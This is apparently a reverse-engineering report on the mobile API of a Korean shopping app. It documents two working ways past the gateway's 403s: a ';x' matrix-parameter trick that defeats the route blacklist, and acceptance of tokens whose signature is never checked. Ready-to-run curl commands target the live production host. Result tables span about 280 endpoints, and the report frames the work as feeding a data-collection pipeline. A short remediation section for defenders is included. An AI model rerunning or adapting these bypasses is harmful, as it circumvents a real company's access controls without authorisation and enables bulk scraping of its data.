# PDP unlocked — the 403 has two orthogonal causes; neither signing nor device trust gates data access

> **English** | [中文](PDP-ROUTING-BYPASS.zh-CN.md)

> **Conclusion (two orthogonal causes + one global prerequisite):** the 403 on read endpoints
> is **not a signature-correctness problem, and not Play Integrity / a hardware gate**. Admission
> is decided by three non-substitutable switches:
>
> | Switch | Condition that triggers 403/401 | How to break it | Representative routes |
> |---|---|---|---|
> | **A. Route blacklist** | the literal `method+path` hits a blacklist template (the gateway string-matches **before** normalization) | insert a `;matrix` mid-segment (the backend `removeSemicolonContent` strips it first, so the gateway already mismatched) | PDP 2333 / search-filter 152 / reco / campaigns / splash / single-ad |
> | **B. Missing token** | the `x-cp-s` header is absent | send any **structurally valid** `x-cp-s` — **the server does not verify its cryptographic value** (a corrupted s1 still 200s) | home/main |
> | **C. Global prerequisite** | `coupang-app` is missing | send a valid `coupang-app` descriptor (+ KR egress IP) | all |
>
> **A and B are orthogonal, not substitutes:** a valid token does nothing for PDP (still 403), and
> `;x` is not what breaks home/main's 403 (the token is). None of the three has anything to do with
> signature correctness or device trust. This explains why the earlier "403 attribution" was so
> confused: **the root cause of the 403 differs per route.**
>
> This **disproves** the deliverables' core attribution (see the old L6 "hardware-integrity gate,
> unbypassable in software" in `SECURITY-MODEL.md`). **Strategic implication:** for the **data-access**
> goal, the entire `s1` reversal (`FINDINGS.md`) **is not required** — it is a protocol-RE result about
> "how the app constructs the signature," but the server **barely verifies the signature value** on
> these read endpoints. The two things must be told apart.

Verification convention: rows from **this independent reproduction (2026-12-06)** are tagged `[repro]`;
the rest, from the original discovery report, are tagged `[report]`.

> **⚠️ Operational protocol (must-read, corrected 2026-12-06)**
> 1. **HTTP 200 ≠ unlocked.** The criterion must be the body's `rCode`: `RET0000` **and** >200 B is real
>    data; `RET0002` = missing business params, `RET9999` = business error, `RET0000` ≤200 B (often 39 B)
>    = empty scaffold. Recording only the HTTP status miscounts half the "failures" as "passes."
> 2. **`;x` is not a universal fix — it breaks routes that already work.** The `;` segment is taken as
>    part of the path/param by downstream handlers, voiding business-param parsing. Measured `[repro]`:
>    `/v3/intro` literal → **200 RET0000 6,345 B**, but `/v3;x/intro` degrades to **200 RET0002 465 B**.
> 3. **Correct flow: request literal first; only if literal 403s, add a `;x` mid-segment; judge both
>    steps by `rCode`.** `;x` is only for class-A (literal-403) routes.
> 4. **Class A splits further by resolver (two routes confirmed 2026-12-06):** `;x` works only on
>    **SDP-platform** routes (matrix params are stripped, e.g. PDP 2333/2334/2335); it **never** works on
>    **GenericPageResolver** routes (which need the exact template and do not strip matrix params — with
>    `;x` they report `Not matched pageMapping pattern`, e.g. `link-categories/components`,
>    `pages/43/search-home`). Judge the route's resolver before inserting `;x`.

---

## 1. Independent reproduction (2026-12-06, PKB110 real device)

Device: OnePlus/OPPO **PKB110** / Android **16** (SDK 36) / arm64-v8a,
`ro.boot.flash.locked=1`, `ro.boot.verifiedbootstate=green`, no root (shell uid 2000),
egress IP = **Korea Telecom / Jeonju / KR** (satisfies L2). App `com.coupang.mobile` **9.5.2**.

Requests are sent on the real device via `adb shell curl` (KR egress). Key: **no `x-cp-s`, no
`X-Signature` at all, and deliberately a non-matching emulator `coupang-app` descriptor**
(`sdk_gphone64_arm64` / Android 14) — keeping only `coupang-app` (hard requirement) + UA + KR
headers. Same header set, **only the path changes**:

| Path (PDP main doc 2333, `pid=9521960867`) | Result | `[repro]` |
|---|---|---|
| `/modular/v1/endpoints/2333/sdp/v2/platform/products/{pid}` (literal) | **403 · RET9999 · 112 B** | ✅ |
| `.../sdp/v2/platform;x/products/{pid}` (mid-segment `;x`) | **200 · RET0000 · 112,490 B · real rData** | ✅ |
| `.../sdp/v2/platform/products/{pid};x` (**last segment** `;x`) | **403 · RET9999 · 112 B** | ✅ |
| `/v3/intro` (baseline control) | **200 · RET0000 · 6,345 B** | ✅ |
| `/v3/categories/home` (literal) | **403 · 112 B** | ✅ |
| `/v3/categories;x/home` (mid-segment `;x`) | **200 · RET0002** (reaches origin, missing params) | ✅ |

The 200 document is genuinely the real PDP (not an error page disguised as 200): `originalPrice=356000`,
`finalPrice=227000`, real `itemId=28386570866` / `vendorItemId=95338123422`, `soldOut=false`, full
`stockStatus` (Nike Air Force 1 '07 LV8, matching the original report's numbers).

**Reading (this independent repro reinforced the report's two most counter-intuitive points):**
zero signature + a non-matching device descriptor, `platform;x` still 200s with the full 112 KB of real
data ⇒ **the 403 is unrelated to the signature and unrelated to device trust/descriptor — only to path
spelling.** Because this passes with zero signature, one can further infer: **signature verification and
the route blacklist live in the same pre-filter layer that `;x` bypasses** — it's not "the PDP endpoint
accepts unsigned requests," it's "`;x` bypasses that pre-filter layer wholesale."

### Reproduction commands (rerun directly)

```bash
# On the real device (KR egress), APP = any coupang-app descriptor
APP=$(cat /data/local/tmp/app.txt)
H=(-H "coupang-app: $APP" -H "User-Agent: okhttp/4.9.3" \
   -H "X-COUPANG-TARGET-MARKET: KR" -H "X-COUPANG-ORIGIN-REGION: KR")
PID=9521960867
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "${H[@]}" \
  "https://cmapi.coupang.com/modular/v1/endpoints/2333/sdp/v2/platform/products/$PID"        # 403 112
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "${H[@]}" \
  "https://cmapi.coupang.com/modular/v1/endpoints/2333/sdp/v2/platform;x/products/$PID"       # 200 112490
```

---

## 1bis. Discriminating the two orthogonal causes (2026-12-06, PKB110 real device) `[repro]`

Same real device, KR egress. The token is taken from a real captured `x-cp-s` (724 B, `c1..c9, s1, s2, s3, s6`
complete), but its `c3` timestamp / `c9` counter are days-old; a second "value-corrupted" token was made by
**changing the first 8 bytes of `s1` to `AAAAAAAA`**.

| Request (one variable changed) | Result | Reading |
|---|---|---|
| **home/main** with only `coupang-app`+UA (no token) | **403 · 109 B** | missing token → blocked (cause B) |
| home/main **+ old but structurally valid token** | **200 · 136,024 B real data** | token **present** → unblocked |
| home/main **+ token with corrupted `s1`** | **200 · 136,024 B** | ⇒ **server does not verify `s1`'s cryptographic value, only that the header is structurally valid** |
| home/main + token + mid-segment `;x` | 200 · 169 B (stub) | `;x` doesn't change home/main's unblock (that's the token); the route changes, so it returns a stub |
| **PDP 2333 + valid token, no `;x`** | **403 · 108 B** | ⇒ **the token does nothing for class-A routes** |
| **PDP 2333 + `;x`, no token** | **200 · 112,490 B** | ⇒ `;x` is the break for class A |

**Key:** row 3 (corrupted s1 still 200) is a notch stronger than "old token still 200" — it rules out the
"just a replay window" explanation and nails down that **home/main doesn't verify the signature value**.
Rows 5/6 prove A (route) and B (token) are **orthogonal**: each fixes its own thing, neither substitutes.

> **Boundary (honestly flagged):** "corrupted s1 still 200" is only verified on **home/main** so far. Whether
> all class-B routes behave this way, and whether a **structural** floor check exists (c3 time window / field
> completeness / valid base64), is not exhausted — this token was real-structured with only the `s1` value
> altered. A "never verifies the value globally" conclusion needs a few more class-B routes + a structurally
> invalid token.

---

## 2. Extended matrix from the original report `[report]`

> The following were not each re-run in the 2026-12-06 repro; recorded per the original discovery report;
> the mechanism matches this repro.

- The `;`'s **value** is irrelevant (`x` / `1` / empty / `k=v` all work); the **position** must be a
  **mid-segment** (not the last product-id segment).
- Holds for new products too (`9816951075`, `platform;x` → 200 · 103,247 B) ⇒ not a single-product cache fluke.
- **Not CDN cache:** bypass responses carry `server: envoy`, `x-edge-to-origin-time`, `x-cp-envoy-duration`,
  no `age`/`x-cache`; the same path with different queries returns different lengths (112 KB skeleton vs 17 KB
  trimmed) ⇒ origin generates in real time.
- The same trick works on other "blocked" routes:

| Route | literal | with `;x` |
|---|---|---|
| `/modular/v1/endpoints/1/recommendation/feeds` (reco stream) | 403 | **200 · 586,304 B · RET0000** |
| `/modular/v1/pages/43/search-home` | 403 | 200 · RET0002 (missing params) |
| `/modular/v1/pages/47/sdp-atf-ads/{pid}/1` | 403 | 200 · RET0002 (missing params) |
| `/modular/v1/endpoints/12434/sdp/v2/platform/independent-handlebar/...` | 403 | **200** |
| `/v3/products/{pid}` | non-JSON | 200 · RET0002 |

⇒ what's "blocked" is not the data, it's the **spelling**. The ones that actually return a full payload are
**2333 PDP** and **recommendation/feeds**; v3/categories, search-home, sdp-atf-ads, v3/products reach origin
with `;x` but RET0002 (missing business params).

### PDP document structure (SDP / server-driven UI) `[report]`

```
2333 ;x → rData.pageList[6]: PAGE_ATF(46 widgets) / HANDLEBAR / PRICING_HANDLEBAR /
                             OPTION_PICKER / PAC_HANDLEBAR / UPROTOCOL_BOTTOM_SHEET
          contains 8 sub-doc URLs for 2334 (one per size) + 1 handlebar URL for 2335
2334 ;x → TYPE_BASE_INFO: itemBasicInfo{itemName,itemId,vendorItemId} /
                          priceInfo{finalPrice,originalPrice,discountRate} /
                          stockInfo{soldOut,stockStatus}  ← incl. "Low in stock (1 left)"
2335 ;x → handlebar: seller / shipping / promo blocks (the seller field is here, the one
                     previously-missing field)
```

Field coverage **9/9**: `productId`, `name`, `options`, `brand`, `category`, `seller`, `listPrice`,
`salePrice`, `discountPct`.

---

## 2bis. Real coverage and data surfaces (honest accounting, 2026-12-06) `[report]`

> Erratum: the earlier 72-route sweep recorded only HTTP status and miscounted `200+RET0002/RET9999` as
> "passes." Re-judging the 34 status-200 routes by `rCode`, **only 6 actually return data (`RET0000` and
> >200 B)**; 10 empty scaffolds (≤200 B), 12 `RET0002` missing-params, 3 `RET9999` business errors, 3
> empty/failed.

**6 surfaces confirmed returning data:**

| Surface | Route | Method | Size |
|---|---|---|---|
| PDP full fields (9/9) | `2333 .../platform;x/products/{pid}` + `2334`/`2335` variants | `;x` | 112 / 90 / 103 KB |
| Brand product list | `pages/11/products/brand-shop` | literal | 116 KB |
| Home waterfall feed | `pages/32/home/main` | literal + any `x-cp-s` | 137 KB |
| Category tree | `v3/categories/all` | literal | 176 KB |
| Reviews | `v3/review/bestReview` | literal | 174 KB |
| Reco stream (**unstable**) | `endpoints/1/recommendation/feeds` | `;x` | 581 KB once, then often 0 B |

**Not cracked, by cause (4 classes):**
1. **Missing params (12, the biggest block):** `152 search-filter`, `campaigns/*`, `link-categories/components/*`,
   `option-list`, `products/components`, etc. — **the door is open (200); it's a parameter-reconstruction effort,
   not a permission problem.**
2. **Empty scaffold (10, returns 39 B `RET0000 성공` with no content):** nudge/popup types
   (`10057/10099/12752/12786/13017/5553`), need userId/state.
3. **Business error (3, `RET9999`):** `12602 trafficSplit`, `2338 option-list`, `v3/review/rating`.
4. **Completely untouched:** all **POST** endpoints (search main / add-to-cart / telemetry,
   `abtest/tracking`=405), **logged-in state** (cart/wishlist/order/my-page), the **sid-requiring home grid**,
   the **search main link** (`viewer/search` still `RET9999`), and **pagination** (`nextPageKey` /
   `continuationToken` semantics).

**Coverage ledger (early):** the corpus yields **422** extractable paths; the static inventory has 292 endpointIds.

### Full scan (2026-12-06, 281/285 ≈ 98.6% coverage) `[report]` + audit correction `[repro]`

After scanning 254 untested endpoints: `RET0000` >300 B **20** (32 cumulative), `RET0000` ≤300 B scaffolds 91,
`RET9999` (mostly POST/login-required) 110, 404 16, **403 only 7** (3 of which `;x` can break). **403-blocked
share <2%** — again confirming "the 403 is a localized phenomenon, not a universal hardware gate."

> **⚠️ Audit correction (2026-12-06 real-device re-check): the "RET0000 and >300 B = has data" criterion
> miscounts empty scaffolds as data.** Two "weak-login-state" routes the report highlighted:
> - `12940 /v3/members/wish-items-v2` (9,476 B), `1257173 /frequent-bought-item/list` (9,549 B): unauthenticated,
>   they do 200 RET0000, but the body has **zero product entities** (no productId/itemName/salesPrice/vendorItemId),
>   only `revision`/`pageUUID`/`expiresAt`/`nextPageKey:"false"` template + pagination metadata ⇒ **empty
>   personalized container, not a data leak.** Listing them as "noteworthy weak-login-state data" was a **false
>   positive**.
> - Contrast `11068 /api/v2/viewer/live-home` (217,233 B): **129 productIds + 129 vendorItemIds, real data.**
>
> ⇒ **the criterion should be "contains real product/content entities" (count productId / entities), not byte
> count.** The 20/32 "has data" bucket should be re-reviewed accordingly.

**New surfaces re-verified as real data:** `11068 live-home` (217 KB, 129 products). Other real-data candidates
the report lists (not each re-verified): the live family (`11065`/`125717`/`11069`), reviews (`12963 bestReview`
149 KB / `11072` preview), travel (`34` layout 74 KB), templates (`12521` 126 KB), search
(`12994 autocomplete` / `12730 search-home/banner` / `12385 recommended-creators`) — all to be re-checked against
the entity criterion before counting.

**Accurate framing (replacing the earlier "PDP fully unlocked" phrasing):** confirmed **PDP + brand-shop +
home feed + category tree + reviews + two reco streams** = 6 surfaces; the two admission mechanisms (`;x`
routing bypass, `x-cp-s` missing-header/unverified-value) are understood; but **param classes / POST / login /
pagination** are all untouched — coverage ≈15%.

**Next-step ROI (ordered by "door already open, only params missing"):**
1. **Search main link — ⚠️ scoped (2026-12-06); the cheap-corpus path is exhausted, needs smali RE or a real request capture.**
   - **Main search `endpoints/12384/api/v1/viewer/search?q=<kw>`**: reaches the app but **RET9999** (just `q`
     isn't enough; 56 B generic system error, no `rand`, `;x` doesn't change it). The missing params / whether a
     POST body is needed cannot be inferred from the error body — needs digging the search request construction
     from smali, or capturing a full request from real app search traffic.
   - **`search-home` (pages/43)**: literal 403 → `;x` RET0002 `GenericPageResolver Not matched` — **another
     GenericPageResolver route, `;x` can't break it** (same as link-categories).
   - **`seller/collection/search` (pages/29)**: 200 RET0000 but `entityList:[]`, missing seller/collection context.
   - The only ready search instance in the corpus is `?q=나이키` (Nike); fed alone it's RET9999 ⇒ search params,
     unlike PDP, can't be copied from the parent response.
2. ~~`pages/1/link-categories/components/{cid}`~~ **✗ scoped (2026-12-06): `;x` has no solution, stop investing.**
   This route uses **GenericPageResolver**, which requires exact template matching **and does not strip matrix
   params**; literal hits the gateway blacklist → 403, with `;x` anywhere → gateway admits but backend reports
   `[GenericPageResolver] Not matched pageMapping pattern ... with requestUri(...;x...)` → RET0002 (verified at
   all 4 `;x` positions). Neither `token` nor `sid` headers change the result. **This corrects the report's
   classing it as "door open, only params missing"** — it's "class A that `;x` can't break." The alternate
   entry its home response gives, `endpoints/588/v2/category/navigator/browsing?componentId={cid}`, does 200
   RET0000 literal, but for grid-component ids (e.g. 114190) returns a `modules:[]` scaffold — 588 wants a real
   category id, not a grid-component id, and the corpus has no filled instance.
3. ~~`option-list` / `campaigns`~~ **✅ verified (2026-12-06):** **copying params from the PDP response to hit
   sub-docs works.** The PDP (2333) body contains 8 `2334` URLs (one per size, with full queries) + 1 `2335`
   handlebar + 1 `597` URI. Per the literal-first protocol: `597` literal 200; `2334`/`2335` literal 403 →
   mid-segment `;x` → **200 RET0000** (104 KB / 17 KB). Copying all 8 size variants yields the full
   **size × price × stock** matrix, and `2335` fills in `seller` (FARFETCH) + shipping. Data landed in
   [`data/pdp_9521960867_variants.jsonl`](../data/pdp_9521960867_variants.jsonl) (Nike AF1, 227,000/356,000/-36%,
   US 8–12, several sizes `품절`, two `품절임박 1개 남음`). **9/9 fields closed.**
4. POST surface: first dig the `abtest/tracking` body shape from smali, then batch-test.

---

## 3. Prior conclusions that must be corrected

| Old conclusion (old `SECURITY-MODEL.md` / 23-stage deliverable) | Revision |
|---|---|
| "root cause of high-value-route 403 = Play Integrity `STRONG` + hardware Key Attestation, unbypassable in software" | **Attribution wrong.** The same real device (locked/green, no STRONG credential), **zero signature** + `;x`, 200s ⇒ the 403 is decided by **route-template matching**, unrelated to device trust |
| "L6 is the only ceiling wall / PDP unreachable" | L6 is **not** the data-access wall; PDP is **fully reachable**, 9/9 fields |
| "emulator/modified device can't get STRONG ⇒ always 403" | the 403 is unrelated to device state; a real device without `;` also 403s (so does the app itself) |
| `x-cp-s`/`X-Signature` is an admission prerequisite | that pre-filter layer is bypassable wholesale via `;x`; brand-shop never needed those two headers |

**Still holds:** the signing-chain reversal (`s1` keyless 3-stage cascade, `M=enc(A)‖seam‖enc(B)`, device-free
Unicorn signing — see `FINDINGS.md` / `SIGNING.md`) is correct at the **protocol layer**; the `coupang-app`
descriptor is a genuine hard requirement (missing → 401); a KR egress IP is a genuine hard requirement (L2).

**Reporting framing:** attribute "got the data" to the **routing-layer defect** (template matching vs backend
normalization mismatch), and list "signature/integrity" separately as a **protocol-RE result**. The two must
not be conflated — otherwise the question "can you still get through without the signature?" collapses the story
(this repro proves: yes).

---

## 4. Remediation advice for defenders (the positive value of this research)

1. **Route admission must happen after normalization:** normalize `;matrix`, `//`, `/./`, trailing slash,
   case first, then match against templates. The current implementation "matches the un-normalized raw string
   first, then the backend normalizes and routes" — that's the gap.
2. Base the admission decision on the **parsed route ID** (endpointId + resource id), not the raw path string.
3. Fuzz multiple spellings of the same resource for consistency (`;` / `%2f` / case / repeated slashes), and add
   it to WAF regression.
4. If you must gate by device trust, base the decision on the **attestation inside the token**, not a path
   whitelist.

---

## 5. Operational fragility (offensive side)

This bypass is **one gateway-normalization config fix away from death**: any one of the fixes above closes it on
deploy. Any collection pipeline relying on `platform;x` for data **must flag this risk explicitly** and keep the
ability to "fall back to the compliant signing chain" (the signing-chain reversal is closed and can serve as the
fallback path after a normalization fix).

---

## 6. Connection setup (probe machine → remote real-device adb)

```bash
# the remote localhost:1 is the adbd entry (this platform exposes adb on port 1); SSH allows port-forward only
ssh -oServerAliveInterval=10 -oServerAliveCountMax=6 -oExitOnForwardFailure=yes \
    -p 1824 s@HOST -Nf -L 57207:localhost:1
adb connect localhost:57207 && adb -s localhost:57207 shell getprop ro.product.model
```

The tunnel drops when idle, so a self-healing reconnect loop is needed (build tunnel → `adb connect`, rebuild
when it detects 57207 is no longer listening).
